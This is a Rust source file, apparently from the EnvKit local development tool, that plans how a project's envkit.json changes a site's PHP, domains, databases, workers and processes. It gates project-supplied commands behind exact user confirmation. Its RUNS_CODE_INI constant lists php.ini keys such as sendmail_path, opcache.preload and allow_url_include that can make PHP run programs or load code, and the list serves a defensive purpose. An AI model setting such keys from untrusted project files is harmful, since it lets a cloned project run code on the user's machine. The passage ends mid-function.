//! The envkit.json plan (#144): a parsed file compared with a site's current setup, the registry
//! patches a selection of plan items turns into, and the ownership record of what an Apply
//! created (Electron's planProjectConfig, planProjectConfigOwnership, projectConfigManaged,
//! nextProjectConfigManaged, projectConfigPatches, projectConfigPhpRuntimeSteps,
//! defaultProjectConfigKeys and friends in src/engine/project-config.ts).
//!
//! Pure: every fact about the machine comes in through [`Env`]. The file is ADDITIVE by default —
//! aliases are unioned, workers/processes upserted by label, nothing the site has that the file
//! does not mention is touched by the default Apply. The one exception is opt-in: a worker,
//! process or alias an Apply CREATED (recorded in the site's `project_config_managed`) gets a
//! `remove` row once the file drops it; one the file lists that EnvKit has no record of creating
//! gets an `adopt` row. Neither is ever in the default selection. Node is check-only.

use std::collections::{BTreeMap, BTreeSet};

use serde_json::{json, Map, Value};

use crate::settings::config::Site;
use crate::sites::project_spec::{is_managed_ini_key, version_spec_ok, ProjectConfig};

/// Why an item is blocked, or a note on a change: a translatable code with its parameters.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Reason {
    pub code: &'static str,
    pub params: Vec<(&'static str, String)>,
}

impl Reason {
    pub fn new(code: &'static str, params: &[(&'static str, &str)]) -> Reason {
        Reason { code, params: params.iter().map(|(k, v)| (*k, v.to_string())).collect() }
    }

    fn p(&self, key: &str) -> &str {
        self.params.iter().find(|(k, _)| *k == key).map(|(_, v)| v.as_str()).unwrap_or("")
    }

    /// A plan note: `{text, code, params}`.
    pub fn to_json(&self) -> Value {
        json!({ "text": self.text(), "code": self.code, "params": self.params.iter().map(|(k, v)| (k.to_string(), json!(v))).collect::<Map<_, _>>() })
    }

    /// The English text (REASON_TEXT): what the MCP tool and logs read.
    pub fn text(&self) -> String {
        match self.code {
            "notPhpSite" => "This site does not run PHP".into(),
            "phpNotInstalled" => format!("PHP {} is not installed — install it from Services → PHP", self.p("spec")),
            "phpFrankenphp" => format!(
                "FrankenPHP serves web requests with its embedded PHP {}, not the site's PHP version — switch the web server to nginx, Apache or Caddy to run PHP {} (the site's PHP version still applies to the CLI, Composer and Artisan)",
                self.p("version"),
                self.p("spec")
            ),
            "phpFrankenphpUnknown" => format!(
                "FrankenPHP serves web requests with its embedded PHP, whose version could not be read — switch the web server to nginx, Apache or Caddy to run PHP {} (the site's PHP version still applies to the CLI, Composer and Artisan)",
                self.p("spec")
            ),
            "nodeNotInstalled" => format!("Node {} is not installed — install it from Services → Node or nvm", self.p("spec")),
            "webServerUnavailable" => format!("{} is not available on this platform", self.p("server")),
            "hostnameTaken" => format!("{} is already used by site \"{}\"", self.p("host"), self.p("site")),
            "publicDomain" => format!(
                "{} is a real internet domain: not selected by default. Applied, it is saved for the site but the real website still opens on this computer until you turn on Use on this computer in Site → Configuration",
                self.p("names")
            ),
            "reservedDomain" => format!("{} can't be a site's domain: EnvKit itself needs {} (updates, downloads, sharing, git)", self.p("host"), self.p("domain")),
            "dbWillStart" => format!("{} is not running — it will be started", self.p("engine")),
            "dbNotInstalled" => format!("{} is not installed — install it from Services", self.p("engine")),
            "dbForeignPort" => format!("the site connects to port {}, which is not a MySQL/MariaDB server EnvKit runs", self.p("port")),
            "serviceNotOnOs" => format!("{} is not available on {}", self.p("service"), self.p("os")),
            "serviceNotOnOsClosest" => format!("{} is not available on {}. The closest one is {}", self.p("service"), self.p("os"), self.p("closest")),
            "serviceSystemPackage" => format!("{} is not installed — install it with your system's package manager", self.p("service")),
            "serviceVersionNotOffered" => format!("{} {} can't be installed here. Versions for this computer: {}", self.p("service"), self.p("version"), self.p("versions")),
            "serviceInstallBeside" => format!("{} would be installed next to {}, which stays the main server — choose the one to run in Services → {}", self.p("service"), self.p("main"), self.p("service")),
            "serviceInstallPort" => format!("{} is set to port {} here and the file says {} — change it in Settings → Ports if the project needs that port", self.p("service"), self.p("port"), self.p("wanted")),
            "serviceOtherPort" => format!("{} uses port {} here and the file says {} — change it in Settings → Ports, or set the project's .env to port {}", self.p("service"), self.p("port"), self.p("wanted"), self.p("port")),
            "serviceOtherActive" => format!("{} {} is installed, but {} is the one in use — every site shares it, so switch it yourself in Services → {} → Versions", self.p("service"), self.p("version"), self.p("have"), self.p("service")),
            "serviceOtherVersion" => format!("{} {} is installed and the file asks for {} — every site shares it, so install and switch versions yourself in Services → {} → Versions", self.p("service"), self.p("have"), self.p("version"), self.p("service")),
            "serviceNoneActive" => format!("{} {} is installed, but no version is in use — choose one in Services → {} → Versions", self.p("service"), self.p("have"), self.p("service")),
            "serviceKeyIgnored" => format!("{} is not something this EnvKit knows, so it is ignored", self.p("key")),
            "laravelOnlyScheduler" => "Scheduler is only available for Laravel sites".into(),
            "laravelOnlyWorkers" => "Queue workers are only available for Laravel sites".into(),
            "proxyNoProcesses" => "Custom processes are not available for proxy sites".into(),
            "phpRuntimeMissing" => "No installed PHP to check against — install the project's PHP version first, then reopen the plan".into(),
            "phpExtensionUnavailable" => format!(
                "{} is not available for PHP {} — install it from Services → PHP → Extensions (PECL), or use a PHP build that includes it",
                self.p("ext"),
                self.p("version")
            ),
            "phpExtensionUnknown" => format!(
                "Could not read the modules built into PHP {}, so EnvKit can't tell whether {} is built in — check Services → PHP → Extensions, or run php -m",
                self.p("version"),
                self.p("ext")
            ),
            "phpExtensionFrankenphp" => format!(
                "FrankenPHP's embedded PHP does not have {} on, so web requests can't use it — turn it on under Services → FrankenPHP → Extensions (this item covers the CLI, Composer, Artisan and workers)",
                self.p("ext")
            ),
            "phpIniManaged" => format!("{} is managed by EnvKit and can't be set from envkit.json", self.p("key")),
            "phpIniUnreadable" => format!("PHP {}'s php.ini can't be read ({}), so EnvKit doesn't know its values and won't change it", self.p("version"), self.p("error")),
            "phpIniFrankenphp" => "Applies to the site's PHP for the CLI, Composer, Artisan and workers — FrankenPHP serves web requests with its own settings".into(),
            "removedFromFile" => "EnvKit created this from envkit.json, which no longer lists it — removed only if you select it".into(),
            "notTracked" => "envkit.json lists this, but it was made by hand or by an older EnvKit, so EnvKit never removes it — track it to have a later removal from the file offered here".into(),
            other => other.to_string(),
        }
    }
}

/// One plan row (ProjectConfigPlanItem). `key` is stable and is what `items` selects.
#[derive(Debug, Clone, PartialEq, Default)]
pub struct Item {
    pub kind: &'static str,
    pub key: String,
    pub current: Option<String>,
    pub wanted: String,
    /// same | change | blocked | differs | remove | adopt. `differs`: a service that is here with
    /// another version or port, which an Apply never touches.
    pub state: &'static str,
    pub reason: Option<Reason>,
    /// web_server: changes the whole stack, applied only when named.
    pub global: bool,
    /// php_extension / php_ini: the PHP version checked and written to.
    pub php_version: Option<String>,
    /// php_extension / php_ini changes: the OTHER sites on that PHP version.
    pub shared_with: Vec<String>,
    /// envkit.local.json set or changed it.
    pub local: bool,
    /// domain / aliases: the real internet names (`shop.com`) the change adds. Never part of the
    /// default selection: a cloned project's file must not pick a real website for this computer
    /// (envkit-releases#256 review). Applied, they are saved for the site but not mapped until the
    /// user turns on Use on this computer (Site → Configuration).
    pub public_names: Vec<String>,
    /// process add/change that leaves it enabled: the command it starts, taken from the project
    /// file (envkit-releases#265).
    /// Never part of the default selection, and an apply runs it only when the caller passes this
    /// exact command back as confirmed (the user saw it and agreed).
    pub command: Option<String>,
    /// With `command`: the folder it runs in (relative to the site root; None = the root) and its
    /// environment variables (a value the file leaves empty keeps the current one and shows as
    /// "(current value)"). Both change what the command does, so both are shown and confirmed.
    pub cwd: Option<String>,
    pub env: Vec<(String, String)>,
    /// With `command`: the text the caller passes back to confirm it — the command, then a
    /// `cwd: …` line and one `env: K=V` line per variable (just the command when it has neither).
    /// A changed command, folder or variable gives a different text, so an old confirm no longer
    /// matches.
    pub confirm: Option<String>,
    /// A change after which code from the project runs on its own: the scheduler on, a queue worker
    /// that is on, a php.ini value that names a program or a file PHP runs. Not in the default
    /// selection of an AI call ([`default_keys_for_ai`]).
    pub runs_code: bool,
    /// service: the version Apply installs. Never part of the default selection (a download
    /// that every site shares).
    pub install: Option<String>,
}

impl Item {
    fn new(kind: &'static str, key: impl Into<String>, current: Option<String>, wanted: impl Into<String>, state: &'static str) -> Item {
        Item { kind, key: key.into(), current, wanted: wanted.into(), state, ..Default::default() }
    }

    fn because(mut self, reason: Reason) -> Item {
        self.reason = Some(reason);
        self
    }

    fn blocked(mut self, reason: Reason) -> Item {
        self.state = "blocked";
        self.reason = Some(reason);
        self
    }

    /// The row as the plan answers it (Electron's field names).
    pub fn to_json(&self) -> Value {
        let mut o = Map::new();
        o.insert("kind".into(), json!(self.kind));
        o.insert("key".into(), json!(self.key));
        o.insert("current".into(), json!(self.current));
        o.insert("wanted".into(), json!(self.wanted));
        o.insert("state".into(), json!(self.state));
        if let Some(r) = &self.reason {
            o.insert("reason".into(), json!(r.text()));
            o.insert("reasonCode".into(), json!(r.code));
            if !r.params.is_empty() {
                o.insert("reasonParams".into(), Value::Object(r.params.iter().map(|(k, v)| (k.to_string(), json!(v))).collect()));
            }
        }
        if self.global {
            o.insert("global".into(), json!(true));
        }
        if let Some(v) = &self.php_version {
            o.insert("phpVersion".into(), json!(v));
        }
        if !self.shared_with.is_empty() {
            o.insert("sharedWith".into(), json!(self.shared_with));
        }
        if self.local {
            o.insert("origin".into(), json!("local"));
        }
        if !self.public_names.is_empty() {
            o.insert("publicNames".into(), json!(self.public_names));
        }
        if let Some(v) = &self.install {
            o.insert("install".into(), json!(v));
        }
        if let Some(c) = &self.command {
            o.insert("command".into(), json!(c));
            if let Some(d) = &self.cwd {
                o.insert("cwd".into(), json!(d));
            }
            if !self.env.is_empty() {
                o.insert("env".into(), Value::Object(self.env.iter().map(|(k, v)| (k.clone(), json!(v))).collect()));
            }
            o.insert("confirm".into(), json!(self.confirm));
        }
        Value::Object(o)
    }
}

/// A database engine's state for the plan.
#[derive(Debug, Clone, PartialEq)]
pub enum DbState {
    /// Running: these databases exist.
    Known(Vec<String>),
    /// Stopped (or unreadable): it will be started.
    Unknown,
    /// Can't be used for the site here (not installed, a foreign port).
    Blocked(Reason),
}

/// One installed PHP version as the plan sees it (ProjectConfigPhpRuntime).
#[derive(Debug, Clone, PartialEq, Default)]
pub struct PhpRuntime {
    pub version: String,
    /// On (php.ini lines + compiled in), lowercase.
    pub enabled: Vec<String>,
    /// Can be turned on, lowercase.
    pub available: Vec<String>,
    /// false when the compiled-in modules could not be read.
    pub modules_known: bool,
    /// Current values of the declared keys (absent = no active line).
    pub ini: Vec<(String, String)>,
    /// Why php.ini couldn't be read (`ini` then says nothing about it).
    pub ini_error: Option<String>,
    pub shared_with: Vec<String>,
}

/// What the planner knows about this machine (ProjectConfigEnv).
#[derive(Debug, Clone, PartialEq, Default)]
pub struct Env {
    pub tld: String,
    pub installed_php: Vec<String>,
    /// The default PHP: in this build an unpinned site runs it, and pinning a site to it stores no
    /// pin, so a spec it satisfies is already true for an unpinned site.
    pub default_php: Option<String>,
    pub installed_node: Vec<String>,
    pub web_server: String,
    /// FrankenPHP's embedded PHP_VERSION when it serves and the file declares php.
    pub frankenphp_php: Option<String>,
    pub unavailable_web_servers: Vec<String>,
    pub is_laravel: bool,
    /// Per engine ("mysql" | "postgres" | "mongodb").
    pub databases: Vec<(String, DbState)>,
    /// What this machine has of the services the file lists.
    pub services: Vec<crate::sites::project_services::Fact>,
    /// host → the OTHER site that serves it.
    pub hostname_owners: Vec<(String, String)>,
    pub php_runtime: Option<PhpRuntime>,
    /// FrankenPHP's on extensions, when it serves and the file declares extensions.
    pub frankenphp_extensions: Option<Vec<String>>,
}

impl Env {
    fn owner(&self, host: &str) -> Option<&str> {
        self.hostname_owners.iter().find(|(h, _)| h == host).map(|(_, s)| s.as_str())
    }
    fn db(&self, engine: &str) -> &DbState {
        self.databases.iter().find(|(e, _)| e == engine).map(|(_, s)| s).unwrap_or(&DbState::Unknown)
    }
}

pub fn db_engine_label(engine: &str) -> &'static str {
    match engine {
        "mysql" => "MySQL/MariaDB",
        "postgres" => "PostgreSQL",
        _ => "MongoDB",
    }
}

fn web_server_label(s: &str) -> &str {
    match s {
        "apache" => "Apache",
        "caddy" => "Caddy",
        "frankenphp" => "FrankenPHP",
        other => other,
    }
}

// ── version specs ────────────────────────────────────────────────────────────

fn version_parts(v: &str) -> Option<Vec<u64>> {
    let s = v.trim();
    let s = s.strip_prefix(['v', 'V']).unwrap_or(s);
    if !version_spec_ok(s) {
        return None;
    }
    s.split('.').map(|p| p.parse().ok()).collect()
}

/// `version` equals `spec` or starts with it ("8.3" matches "8.3.30").
pub fn spec_matches(spec: &str, version: &str) -> bool {
    match (version_parts(spec), version_parts(version)) {
        (Some(w), Some(h)) if h.len() >= w.len() => w.iter().zip(&h).all(|(a, b)| a == b),
        _ => false,
    }
}

fn compare_versions(a: &str, b: &str) -> std::cmp::Ordering {
    let (pa, pb) = (version_parts(a).unwrap_or_default(), version_parts(b).unwrap_or_default());
    (0..pa.len().max(pb.len())).map(|i| pa.get(i).unwrap_or(&0).cmp(pb.get(i).unwrap_or(&0))).find(|o| o.is_ne()).unwrap_or(std::cmp::Ordering::Equal)
}

/// resolvePhpSpec: an exact match wins, else the newest installed version the spec is a prefix of.
pub fn resolve_php_spec(spec: &str, installed: &[String]) -> Option<String> {
    if installed.iter().any(|v| v == spec) {
        return Some(spec.to_string());
    }
    installed.iter().filter(|v| spec_matches(spec, v)).max_by(|a, b| compare_versions(a, b)).cloned()
}

/// nodeSpecSatisfied: installed entries may carry a leading "v".
pub fn node_spec_satisfied(spec: &str, installed: &[String]) -> bool {
    installed.iter().any(|v| spec_matches(spec, v))
}

/// The default PHP, when the site has no version of its own and the default already satisfies the
/// spec: like a pin that does, it stays ("8.3" does not move the site from 8.3.9 to 8.3.30).
fn default_for_spec<'a>(spec: &str, site: &Site, installed: &[String], default: Option<&'a str>) -> Option<&'a str> {
    default.filter(|d| site.php.is_none() && spec_matches(spec, d) && installed.iter().any(|v| v == d))
}

/// projectConfigPhpTarget: the installed PHP the site runs once the plan's `php` item is applied
/// (what extension and ini requirements are checked against and written to).
pub fn php_target(config: &ProjectConfig, site: &Site, installed: &[String], default: Option<&str>, pin_frozen: bool) -> Option<String> {
    let pin = site.php.as_deref().filter(|p| installed.iter().any(|v| v == p));
    if let Some(spec) = config.php.as_deref().filter(|_| !pin_frozen) {
        if let Some(p) = pin.filter(|p| spec_matches(spec, p)) {
            return Some(p.to_string());
        }
        if let Some(d) = default_for_spec(spec, site, installed, default) {
            return Some(d.to_string());
        }
        return resolve_php_spec(spec, installed);
    }
    pin.or(default.filter(|d| installed.iter().any(|v| v == d))).map(str::to_string)
}

/// phpIniValuesEqual: quotes and case ignored, On/1/true/yes alike.
pub fn ini_values_equal(a: &str, b: &str) -> bool {
    fn norm(v: &str) -> String {
        let t = v.trim();
        let t = t.strip_prefix('"').and_then(|x| x.strip_suffix('"')).or_else(|| t.strip_prefix('\'').and_then(|x| x.strip_suffix('\''))).unwrap_or(t);
        let s = t.trim().to_lowercase();
        if ["on", "1", "true", "yes"].contains(&s.as_str()) {
            "1".into()
        } else if ["off", "0", "false", "no", "none", ""].contains(&s.as_str()) {
            "0".into()
        } else {
            s
        }
    }
    norm(a) == norm(b)
}

/// frankenphpBlocksPhp: FrankenPHP runs its own PHP, so no pin satisfies a spec it does not match.
pub fn frankenphp_blocks_php(spec: &str, web_server: &str, frankenphp_php: Option<&str>) -> bool {
    web_server == "frankenphp" && !frankenphp_php.is_some_and(|v| spec_matches(spec, v))
}

// ── workers / processes ──────────────────────────────────────────────────────

fn same_label(a: &str, b: &str) -> bool {
    a.trim().to_lowercase() == b.trim().to_lowercase()
}

fn label(v: &Value) -> &str {
    v.get("label").and_then(Value::as_str).unwrap_or("")
}

/// The file's declared fields on top of `base` (the label is the match key, so a matched entry
/// keeps its own).
fn overlay(base: &Value, file: &Map<String, Value>) -> Value {
    let mut out = base.as_object().cloned().unwrap_or_default();
    for (k, v) in file {
        if k != "label" {
            out.insert(k.clone(), v.clone());
        }
    }
    Value::Object(out)
}

fn merge_worker(file: &Map<String, Value>, existing: Option<&Value>) -> Value {
    let base = existing.cloned().unwrap_or_else(|| json!({ "id": crate::sites::queue_workers::new_id(), "label": label(&Value::Object(file.clone())), "enabled": true }));
    overlay(&base, file)
}

/// Export writes env names with empty values: an empty value keeps the one the process has.
fn merge_process(file: &Map<String, Value>, existing: Option<&Value>) -> Value {
    let f = Value::Object(file.clone());
    let base = existing.cloned().unwrap_or_else(|| json!({ "id": crate::sites::queue_workers::new_id(), "label": label(&f), "command": f["command"], "enabled": true }));
    let mut file = file.clone();
    if let Some(env) = file.get("env").and_then(Value::as_object) {
        let current = existing.and_then(|e| e.get("env")).and_then(Value::as_object);
        let filled: Map<String, Value> = env
            .iter()
            .map(|(k, v)| {
                let keep = v.as_str() == Some("");
                (k.clone(), if keep { current.and_then(|c| c.get(k)).cloned().unwrap_or_else(|| json!("")) } else { v.clone() })
            })
            .collect();
        file.insert("env".into(), Value::Object(filled));
    }
    overlay(&base, &file)
}

/// The text that confirms a process command: the command, then `cwd: …` and `env: K=V` lines.
pub fn confirm_text(command: &str, cwd: Option<&str>, env: &[(String, String)]) -> String {
    let mut t = command.to_string();
    if let Some(d) = cwd {
        t.push_str(&format!("\ncwd: {d}"));
    }
    for (k, v) in env {
        t.push_str(&format!("\nenv: {k}={v}"));
    }
    t
}

/// Fills a process item's command, cwd, env and confirm text from the merged (normalized)
/// process. An env value the file leaves empty (or does not name) is the user's own: shown as
/// "(current value)", never echoed.
fn set_command(item: &mut Item, file: &Map<String, Value>, merged: &Value) {
    let Some(command) = merged["command"].as_str().map(str::trim).filter(|c| !c.is_empty()) else { return };
    let cwd = merged["cwd"].as_str().map(str::trim).filter(|d| !d.is_empty() && *d != ".").map(str::to_string);
    let from_file: BTreeMap<String, String> = file.get("env").and_then(Value::as_object).into_iter().flatten().filter_map(|(k, v)| Some((k.trim().to_string(), v.as_str()?.to_string()))).collect();
    let env: Vec<(String, String)> = merged["env"]
        .as_object()
        .into_iter()
        .flatten()
        .map(|(k, v)| {
            let shown = match from_file.get(k) {
                Some(f) if !f.is_empty() => v.as_str().map(str::to_string).unwrap_or_else(|| v.to_string()),
                _ => "(current value)".to_string(),
            };
            (k.clone(), shown)
        })
        .collect::<BTreeMap<_, _>>()
        .into_iter()
        .collect();
    item.confirm = Some(confirm_text(command, cwd.as_deref(), &env));
    item.command = Some(command.to_string());
    item.cwd = cwd;
    item.env = env;
}

fn normalized_worker(w: &Value) -> Value {
    crate::sites::queue_workers::normalize(std::slice::from_ref(w)).ok().and_then(|l| l.into_iter().next()).unwrap_or_else(|| w.clone())
}

fn normalized_process(p: &Value) -> Value {
    crate::sites::site_processes::normalize(std::slice::from_ref(p)).ok().and_then(|l| l.into_iter().next()).unwrap_or_else(|| p.clone())
}

/// The normalized shape minus the id (env sorted): equal right after an apply.
fn fingerprint(n: Value) -> String {
    let mut o = n.as_object().cloned().unwrap_or_default();
    o.remove("id");
    if let Some(env) = o.get("env").and_then(Value::as_object) {
        let mut pairs: Vec<(&String, &Value)> = env.iter().collect();
        pairs.sort_by(|a, b| a.0.cmp(b.0));
        o.insert("env".into(), json!(pairs.iter().map(|(k, v)| json!([k, v])).collect::<Vec<_>>()));
    }
    Value::Object(o).to_string()
}

/// "queue=high · tries=3".
fn summarize(n: &Value) -> String {
    let mut parts = vec![];
    for (k, v) in n.as_object().into_iter().flatten() {
        if k == "id" || k == "label" || v.is_null() || v.as_str() == Some("") {
            continue;
        }
        match v {
            Value::Object(o) => {
                if !o.is_empty() {
                    parts.push(format!("{k}={}", o.keys().cloned().collect::<Vec<_>>().join(",")));
                }
            }
            Value::String(s) => parts.push(format!("{k}={s}")),
            Value::Array(a) => parts.push(format!("{k}={}", a.iter().map(|x| x.as_str().map(str::to_string).unwrap_or_else(|| x.to_string())).collect::<Vec<_>>().join(","))),
            other => parts.push(format!("{k}={other}")),
        }
    }
    parts.join(" · ")
}

fn worker_summary(w: &Value) -> String {
    summarize(&normalized_worker(w))
}

fn process_summary(p: &Value) -> String {
    summarize(&normalized_process(p))
}

// ── plan ─────────────────────────────────────────────────────────────────────

fn on_off(on: bool) -> String {
    if on { "on" } else { "off" }.to_string()
}

fn not_php(framework: &str) -> bool {
    !crate::sites::framework::uses_php(framework)
}

/// php.ini values that make PHP run something by itself, or put text where it can be run: a program
/// or its arguments, a file to load, a log that can be named `x.php` in the served folder, code
/// from another server.
const RUNS_CODE_INI: [&str; 7] = ["sendmail_path", "mail.force_extra_parameters", "mail.log", "opcache.preload", "opcache.error_log", "ffi.preload", "allow_url_include"];

fn plan_php_runtime(config: &ProjectConfig, framework: &str, env: &Env) -> Vec<Item> {
    let mut items = vec![];
    let extensions = config.php_extensions.clone().unwrap_or_default();
    let ini = config.php_ini.clone().unwrap_or_default();
    if extensions.is_empty() && ini.is_empty() {
        return items;
    }
    let not_php = not_php(framework);
    let runtime = env.php_runtime.as_ref();
    let frankenphp = env.web_server == "frankenphp";
    let mut share = |mut item: Item| {
        if let Some(rt) = runtime {
            item.php_version = Some(rt.version.clone());
            if item.state == "change" {
                item.shared_with = rt.shared_with.clone();
            }
        }
        items.push(item);
    };
    let missing = || Reason::new(if not_php { "notPhpSite" } else { "phpRuntimeMissing" }, &[]);
    for ext in &extensions {
        let key = format!("php_extension:{ext}");
        let Some(rt) = runtime.filter(|_| !not_php) else {
            share(Item::new("php_extension", key, None, "on", "blocked").because(missing()));
            continue;
        };
        let on = rt.enabled.contains(ext);
        let mut item = Item::new("php_extension", key, Some(on_off(on)), "on", if on { "same" } else { "change" });
        if !on && !rt.available.contains(ext) {
            item = item.blocked(Reason::new(if rt.modules_known { "phpExtensionUnavailable" } else { "phpExtensionUnknown" }, &[("ext", ext), ("version", &rt.version)]));
        } else if frankenphp && env.frankenphp_extensions.as_ref().is_some_and(|fp| !fp.contains(ext)) {
            // The CLI side can still be fixed here; FrankenPHP's own list is never changed by a file.
            let r = Reason::new("phpExtensionFrankenphp", &[("ext", ext)]);
            item = if on { item.blocked(r) } else { item.because(r) };
        }
        share(item);
    }
    for (key, value) in &ini {
        let item_key = format!("php_ini:{key}");
        let Some(rt) = runtime.filter(|_| !not_php) else {
            share(Item::new("php_ini", item_key, None, value.clone(), "blocked").because(missing()));
            continue;
        };
        let current = rt.ini.iter().find(|(k, _)| k == key).map(|(_, v)| v.clone());
        if is_managed_ini_key(key) {
            share(Item::new("php_ini", item_key, current, value.clone(), "blocked").because(Reason::new("phpIniManaged", &[("key", key)])));
            continue;
        }
        if let Some(error) = &rt.ini_error {
            share(Item::new("php_ini", item_key, None, value.clone(), "blocked").because(Reason::new("phpIniUnreadable", &[("version", &rt.version), ("error", error)])));
            continue;
        }
        let same = current.as_deref().is_some_and(|c| ini_values_equal(c, value));
        let mut item = Item::new("php_ini", item_key, current, value.clone(), if same { "same" } else { "change" });
        item.runs_code = RUNS_CODE_INI.iter().any(|k| key.trim().eq_ignore_ascii_case(k));
        if frankenphp {
            item = item.because(Reason::new("phpIniFrankenphp", &[]));
        }
        share(item);
    }
    items
}

/// planProjectConfig: one item per thing the file declares, in a fixed order, then the
/// remove/adopt rows. `same` = already true, `change` = would be applied, `blocked` = can't be
/// applied here (the reason says why).
pub fn plan(config: &ProjectConfig, site: &Site, framework: &str, env: &Env) -> Vec<Item> {
    let mut items = vec![];
    if let Some(spec) = &config.php {
        let current = site.php.clone();
        let installed = |v: &str| env.installed_php.iter().any(|x| x == v);
        if not_php(framework) {
            items.push(Item::new("php", "php", current, spec.clone(), "blocked").because(Reason::new("notPhpSite", &[])));
        } else if frankenphp_blocks_php(spec, &env.web_server, env.frankenphp_php.as_deref()) {
            let reason = match &env.frankenphp_php {
                Some(v) => Reason::new("phpFrankenphp", &[("version", v), ("spec", spec)]),
                None => Reason::new("phpFrankenphpUnknown", &[("spec", spec)]),
            };
            items.push(Item::new("php", "php", env.frankenphp_php.clone(), spec.clone(), "blocked").because(reason));
        } else if let Some(c) = current.as_deref().filter(|c| spec_matches(spec, c) && installed(c)) {
            // A pin that already satisfies the spec stays — "8.3" does not force 8.3.29 → 8.3.30.
            items.push(Item::new("php", "php", current.clone(), c, "same"));
        } else if let Some(d) = default_for_spec(spec, site, &env.installed_php, env.default_php.as_deref()) {
            // Unpinned and the default PHP already matches: pinning to it stores nothing.
            items.push(Item::new("php", "php", None, d, "same"));
        } else {
            match resolve_php_spec(spec, &env.installed_php) {
                Some(r) => {
                    let state = if Some(&r) == current.as_ref() { "same" } else { "change" };
                    items.push(Item::new("php", "php", current, r, state));
                }
                None => items.push(Item::new("php", "php", current, spec.clone(), "blocked").because(Reason::new("phpNotInstalled", &[("spec", spec)]))),
            }
        }
    }

    items.extend(plan_php_runtime(config, framework, env));

    if let Some(spec) = &config.node {
        let best = env.installed_node.iter().filter(|v| spec_matches(spec, v)).max_by(|a, b| compare_versions(a, b));
        items.push(match best {
            Some(v) => Item::new("node", "node", Some(v.trim_start_matches(['v', 'V']).to_string()), spec.clone(), "same"),
            None => Item::new("node", "node", None, spec.clone(), "blocked").because(Reason::new("nodeNotInstalled", &[("spec", spec)])),
        });
    }

    if let Some(wanted) = &config.web_server {
        let mut item = Item::new("web_server", "web_server", Some(env.web_server.clone()), wanted.clone(), if *wanted == env.web_server { "same" } else { "change" });
        item.global = true;
        if item.state == "change" && env.unavailable_web_servers.contains(wanted) {
            item = item.blocked(Reason::new("webServerUnavailable", &[("server", web_server_label(wanted))]));
        }
        items.push(item);
    }

    // A hostname another site already serves, or a domain EnvKit itself needs, would be refused on
    // apply — say so now. A real internet name is only noted and left out of the default selection.
    let block_taken = |item: Item, added: &[String]| -> Item {
        if item.state != "change" {
            return item;
        }
        if let Some(host) = added.iter().find(|h| crate::os::hosts_file::classify_host(h, &env.tld) == crate::os::hosts_file::HostKind::Reserved) {
            let domain = envkit_helper::reserved_domain(host).unwrap_or_default();
            return item.blocked(Reason::new("reservedDomain", &[("host", host), ("domain", domain)]));
        }
        let mut item = match added.iter().find_map(|h| env.owner(h).map(|o| (h, o))) {
            Some((host, owner)) => return item.blocked(Reason::new("hostnameTaken", &[("host", host), ("site", owner)])),
            None => item,
        };
        let public: Vec<String> = added.iter().filter(|h| crate::os::hosts_file::classify_host(h, &env.tld) == crate::os::hosts_file::HostKind::Public).map(|h| h.trim().trim_end_matches('.').to_ascii_lowercase()).collect();
        if !public.is_empty() {
            item = item.because(Reason::new("publicDomain", &[("names", &public.join(", "))]));
            item.public_names = public;
        }
        item
    };

    if let Some(domain) = &config.domain {
        let current = site.hostname(&env.tld);
        let wanted = domain.trim().to_lowercase();
        let state = if wanted == current { "same" } else { "change" };
        items.push(block_taken(Item::new("domain", "domain", Some(current), wanted.clone(), state), &[wanted]));
    }

    if let Some(aliases) = config.aliases.as_ref().filter(|a| !a.is_empty()) {
        let current = crate::settings::site_meta::normalize_aliases(site.aliases.iter().map(String::as_str).collect());
        let wanted = crate::settings::site_meta::normalize_aliases(current.iter().chain(aliases).map(String::as_str).collect());
        let added: Vec<String> = wanted.iter().filter(|h| !current.contains(h)).cloned().collect();
        let state = if wanted.len() == current.len() { "same" } else { "change" };
        let item = Item::new("aliases", "aliases", (!current.is_empty()).then(|| current.join(", ")), wanted.join(", "), state);
        items.push(block_taken(item, &added));
    }

    items.extend(crate::sites::project_services::plan(config.services.as_deref().unwrap_or_default(), &env.services));

    for db in config.databases.iter().flatten() {
        let key = format!("database:{}:{}", db.engine, db.name);
        items.push(match env.db(&db.engine) {
            DbState::Blocked(r) => Item::new("database", key, None, db.name.clone(), "blocked").because(r.clone()),
            DbState::Known(names) if names.contains(&db.name) => Item::new("database", key, Some(db.name.clone()), db.name.clone(), "same"),
            DbState::Known(_) => Item::new("database", key, None, db.name.clone(), "change"),
            DbState::Unknown => Item::new("database", key, None, db.name.clone(), "change").because(Reason::new("dbWillStart", &[("engine", db_engine_label(&db.engine))])),
        });
    }

    if let Some(on) = config.scheduler {
        let (current, wanted) = (on_off(site.scheduler_enabled()), on_off(on));
        let state = if current == wanted { "same" } else { "change" };
        let item = Item { runs_code: on, ..Item::new("scheduler", "scheduler", Some(current), wanted, state) };
        items.push(if env.is_laravel { item } else { item.blocked(Reason::new("laravelOnlyScheduler", &[])) });
    }

    for file in config.queue_workers.iter().flatten() {
        let l = label(&Value::Object(file.clone())).to_string();
        let existing = site.queue_workers.iter().find(|w| same_label(label(w), &l));
        let merged = merge_worker(file, existing);
        let same = existing.is_some_and(|e| fingerprint(normalized_worker(e)) == fingerprint(normalized_worker(&merged)));
        let mut item = Item::new("queue_worker", format!("queue_worker:{l}"), existing.map(worker_summary), worker_summary(&merged), if same { "same" } else { "change" });
        item.runs_code = merged["enabled"] != false;
        items.push(if env.is_laravel { item } else { item.blocked(Reason::new("laravelOnlyWorkers", &[])) });
    }

    for file in config.processes.iter().flatten() {
        let l = label(&Value::Object(file.clone())).to_string();
        let existing = site.processes.iter().find(|p| same_label(label(p), &l));
        let merged = merge_process(file, existing);
        let same = existing.is_some_and(|e| fingerprint(normalized_process(e)) == fingerprint(normalized_process(&merged)));
        let mut item = Item::new("process", format!("process:{l}"), existing.map(process_summary), process_summary(&merged), if same { "same" } else { "change" });
        // A process the file keeps (or turns) off starts nothing: the user turns it on later in
        // Site → Processes, where its command is shown.
        if !same && merged["enabled"] != false {
            set_command(&mut item, file, &normalized_process(&merged));
        }
        items.push(if framework == "proxy" { item.blocked(Reason::new("proxyNoProcesses", &[])) } else { item });
    }

    items.extend(ownership(config, site));
    items
}

/// Marks the rows envkit.local.json decided (`adopt:<kind>:<name>` follows the entry it tracks;
/// a `remove` row carries the origin of its ownership record instead).
pub fn mark_local(items: &mut [Item], local_keys: &BTreeSet<String>) {
    for item in items.iter_mut().filter(|i| i.state != "remove") {
        let k = item.key.strip_prefix("adopt:").unwrap_or(&item.key);
